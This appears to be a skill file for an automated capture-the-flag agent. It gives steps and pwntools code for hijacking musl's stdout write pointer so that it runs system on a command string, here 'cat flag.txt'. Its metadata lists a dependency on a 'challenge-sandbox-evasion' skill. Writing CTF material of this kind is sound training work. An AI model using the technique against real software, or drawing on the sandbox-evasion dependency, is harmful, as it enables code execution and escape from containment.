---
id: gap-pwn-musl-file
name: musl FILE structure exploitation
description: Locate musl stdout and overwrite its write pointer with system to hijack output.
category: pwn
triggers: [musl, file structure, fsop, stdout, stdio]
tools: [checksec, gdb, pwntools, nm]
artifacts: []
requires: [attachment]
auto: true
trusted: true
priority: 78
network: false
validation: authored
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview, challenge-sandbox-evasion-79c69c]
references: [skill:pwn-category-overview, skill:challenge-sandbox-evasion-79c69c]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# musl FILE structure exploitation

## Steps

### 1. Confirm musl and locate stdout

```bash
file "{attachment}"
readelf -h "{attachment}" | grep Type
nm "{attachment}" 2>/dev/null | grep -E 'stdout|__stdio_write|system'
```

For musl 1.2.5 the `write` field of `stdout` is at `+0x48`; verify in gdb for the target version.

### 2. Build the write primitive

Use the challenge bug to write chosen bytes at a chosen address. With pwntools:

```python
from pwn import *
context.binary = elf = ELF("{attachment}")
stdout = <stdout_address>
system = elf.sym["system"]
# write is at stdout + 0x48 for musl 1.2.5
target = stdout + 0x48
def w32(addr, val):
    for i in range(4):
        write_byte(addr + i, (val >> (8*i)) & 0xff)
w32(target, system)
```

### 3. Trigger the hijacked write

Place a command string in memory, then call `puts`/`printf` or `exit` so stdio flushes through the overwritten pointer.

```python
payload = b"cat flag.txt\x00"
# write payload to a known buffer, then call puts(buffer)
```

## Expected

`system` runs on the command string and prints the flag.
